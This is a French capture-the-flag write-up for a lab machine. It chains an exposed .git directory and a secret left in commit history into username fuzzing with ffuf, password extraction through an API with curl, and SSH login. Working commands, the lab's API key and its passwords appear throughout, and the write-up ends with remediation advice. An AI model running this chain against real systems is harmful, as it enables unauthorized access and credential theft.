# Grandline

- **Catégorie :** fuzzing
- **Difficulté :** medium (1422 pts)
- **Cible :** `10.10.0.17` (grandline)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Dépôt .git exposé sur le port 8081 (Werkzeug/Flask)
  └─> git-dumper  →  reconstruction du code source (app.py)
        └─> historique git  →  commit "Redact api key" qui fuite l'API key
              └─> endpoint /api/retrieve-d-password/<uname> (clé valide → "Invalid Username")
                    └─> fuzzing du paramètre <uname> (ffuf)  →  users valides : luffy, naruto, zoro
                          └─> l'API renvoie les mots de passe des 3 comptes
                                └─> réutilisation d'identifiants en SSH  →  zoro
                                      └─> user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Découverte de dépôt `.git` exposé (source code disclosure)
- Reconstruction de dépôt Git distant (`git-dumper`)
- Analyse de l'historique Git (secret « redacted » mais présent dans un commit antérieur)
- Analyse de code source (routing Flask, logique d'authentification API)
- Fuzzing de paramètre d'URL (path parameter) avec filtrage de réponse
- Analyse des faux positifs / rabbit holes (leurres)
- Réutilisation d'identifiants (credential reuse) API → SSH

## Outils utilisés

`nmap`, `git-dumper`, `git`, `curl`, `ffuf`, `ssh`, `sshpass`

---

## 1. Reconnaissance - scan Nmap

```bash
nmap -sC -sV -T4 10.10.0.17
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
8081/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.13.5)
|_http-server-header: Werkzeug/3.1.8 Python/3.13.5
| http-git:
|   10.10.0.17:8081/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|_    Last commit message: Add local images instead of internet # Please enter the comm...
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
```

**Analyse :** deux services exposés (SSH, HTTP). Le serveur web est une application **Flask** servie par Werkzeug. Point crucial : le script NSE `http-git` détecte un **dépôt `.git/` exposé** sur `http://10.10.0.17:8081/.git/`. Un dépôt Git accessible publiquement permet de récupérer l'intégralité du code source **et de son historique** - la porte d'entrée de la box.

---

## 2. Récupération du code source - `git-dumper`

Le dépôt `.git/` étant accessible en HTTP, on le reconstruit entièrement en local :

```bash
git-dumper http://10.10.0.17:8081/.git/ ./grandline_src
```

```bash
cd grandline_src && ls
# app.py  static  templates
```

**Explication :** `git-dumper` télécharge les objets du dossier `.git/` exposé (index, objets, refs) et **recrée le dépôt complet**, y compris tout l'historique des commits. Contrairement à un simple `wget` du fichier servi, on récupère ainsi les versions **antérieures** de chaque fichier.

---

## 3. Analyse du code source (`app.py`)

```python
from flask import Flask, render_template, request
app = Flask(__name__)

@app.route('/api/retrieve-d-password/<uname>', methods=['POST'])
def info(uname):
    if(uname == ""):
        return "Username not provided"
    data = request.get_json(force=True)
    if(data['key'] == '<YOUR API_KEY>'):
        if(uname == "admin"):
            return '{"username":"admin","password":"YOURADMINPASSWORD"}'
        else:
            return 'Invalid Username'
    else:
        return "Invalid API Key"

app.run(host='0.0.0.0', port=8081)
```

**Analyse de la logique d'authentification :**

- L'endpoint `/api/retrieve-d-password/<uname>` attend un POST avec un JSON `{"key": "..."}`.
- Si la **clé est mauvaise** → `"Invalid API Key"`.
- Si la **clé est bonne** mais le username inconnu → `"Invalid Username"`.
- Si la clé est bonne **et** le username valide → renvoie `{"username":..., "password":...}`.

Dans la version servie, la clé et les mots de passe sont des **placeholders** (`<YOUR API_KEY>`, `YOURADMINPASSWORD`) - ils ont été « caviardés ». Mais le code source, lui, est versionné : la vraie valeur est peut-être **dans l'historique**.

---

## 4. Fuite du secret dans l'historique Git

```bash
git log --oneline --all
git show 0e68fc9c18190dbbef86a5a3bad44d97f1badc47
```

```diff
commit 0e68fc9c18190dbbef86a5a3bad44d97f1badc47
    Redact api key

diff --git a/app.py b/app.py
     data=request.get_json(force=True)
-    if(data['key']=='57db5c001c802fc4be25afb02cff9bf8'):
+    if(data['key']=='<YOUR API_KEY>'):
```

**Explication :** le développeur a « redacté » l'API key dans un commit intitulé *Redact api key*, croyant la supprimer. Mais **remplacer un secret dans un nouveau commit ne le retire pas de l'historique** : la version précédente reste consultable via `git show`. On récupère ainsi la clé en clair.

**API key obtenue :** `57db5c001c802fc4be25afb02cff9bf8`

> Leçon : un secret commité doit être considéré comme **compromis définitivement**. Le retirer avec un commit suivant ne suffit pas ; il faut le **révoquer** et réécrire l'historique (`git filter-repo`).

---

## 5. Validation de la clé & pivot vers le fuzzing

```bash
curl -s -X POST http://10.10.0.17:8081/api/retrieve-d-password/admin \
     -H "Content-Type: application/json" \
     -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}'
# -> Invalid Username
```

**Point clé :** la réponse est `"Invalid Username"` et **non** `"Invalid API Key"`. D'après la logique du code, cela prouve que **la clé est valide** (on est entré dans le bon bloc `if`), mais que `admin` n'est **pas** un username reconnu sur la version live. Il faut donc **découvrir les usernames valides** → c'est tout l'enjeu **FUZZING** de la box.

---

## 6. Fuzzing du paramètre `<uname>` (ffuf)

```bash
ffuf -w SecLists/Usernames/xato-net-10-million-usernames.txt \
     -X POST \
     -u http://10.10.0.17:8081/api/retrieve-d-password/FUZZ \
     -H "Content-Type: application/json" \
     -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}' \
     -fr "Invalid Username" -t 50
```

```
naruto   [Status: 200, Size: 52]
zoro     [Status: 200, Size: 54]
luffy    [Status: 200, Size: 53]
```

**Explication :**
- `FUZZ` marque l'emplacement à fuzzer (le path parameter `<uname>`).
- `-fr "Invalid Username"` (*filter regexp*) **masque** toutes les réponses contenant « Invalid Username ». Ne restent affichés que les usernames pour lesquels l'API renvoie autre chose → les comptes **valides**.
- Résultat : **3 usernames valides** (thème One Piece / anime).

---

## 7. Extraction des mots de passe via l'API

```bash
for u in naruto zoro luffy; do
  echo -n "$u -> "
  curl -s -X POST http://10.10.0.17:8081/api/retrieve-d-password/$u \
       -H "Content-Type: application/json" \
       -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}'
  echo
done
```

```
naruto -> {"username":"naruto","password":"whatAmIDoingHere?"}
zoro   -> {"username":"zoro","password":"I_G07_L0S7_0Nc3_4G41n"}
luffy  -> {"username":"luffy","password":"ThisIsN0tMyPassword"}
```

| user | password | note |
|------|----------|------|
| naruto | `whatAmIDoingHere?` | leurre (« qu'est-ce que je fais là » - même pas One Piece) |
| luffy | `ThisIsN0tMyPassword` | leurre (« ce n'est pas mon mot de passe ») |
| zoro | `I_G07_L0S7_0Nc3_4G41n` | **vrai compte système** |

**Analyse des rabbit holes :** les 3 usernames existent dans l'API (d'où les 3 hits ffuf), mais **un seul correspond à un vrai utilisateur Linux** avec accès SSH. Les mots de passe eux-mêmes donnent l'indice : ceux de `naruto` et `luffy` sont des trolls qui annoncent explicitement qu'ils ne servent à rien.

---

## 8. Réutilisation d'identifiants - accès SSH (zoro)

```bash
ssh zoro@10.10.0.17          # I_G07_L0S7_0Nc3_4G41n
```

```
Linux grandline 6.8.0-136-generic ... x86_64
zoro@grandline:~$ ls -la
-r-------- 1 zoro zoro   44 Jul 23 13:42 user.txt
```

**Technique :** le mot de passe renvoyé par l'API pour `zoro` est **réutilisé tel quel** pour le compte SSH du même nom (credential reuse). Les comptes `luffy` et `naruto`, testés en SSH, échouent - confirmant qu'il s'agissait de leurres.

---

## 9. Récupération du flag

```bash
cat user.txt
```

```
EPI{********}
```

*(Référence à Zoro : « If I give up now, I'm going to regret it. »)*

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais exposer un dossier `.git/` en production** : bloquer l'accès au niveau du serveur web (ou déployer sans le dépôt). Un `.git/` accessible = code source **et** historique complet offerts à l'attaquant.
- **Un secret commité est compromis** : le « redacter » dans un commit suivant ne l'efface pas. Il faut **révoquer/rotationner** la clé et purger l'historique (`git filter-repo`, `BFG`). Utiliser des variables d'environnement / un gestionnaire de secrets, jamais de secret en dur dans le code versionné.
- **Ne pas exposer un oracle d'énumération** : distinguer les réponses « clé invalide » / « username invalide » permet à l'attaquant de valider la clé puis de brute-forcer les usernames. Renvoyer un message d'erreur **générique et constant**, avec du **rate-limiting** sur l'endpoint.
- **Éviter la réutilisation d'identifiants** entre services (API et SSH partageaient le même mot de passe) : un secret leaké sur un canal ne doit pas compromettre les autres.
- **Ne pas renvoyer de mots de passe en clair via une API**, même protégée par clé : stocker des hashés et ne jamais exposer le secret original.
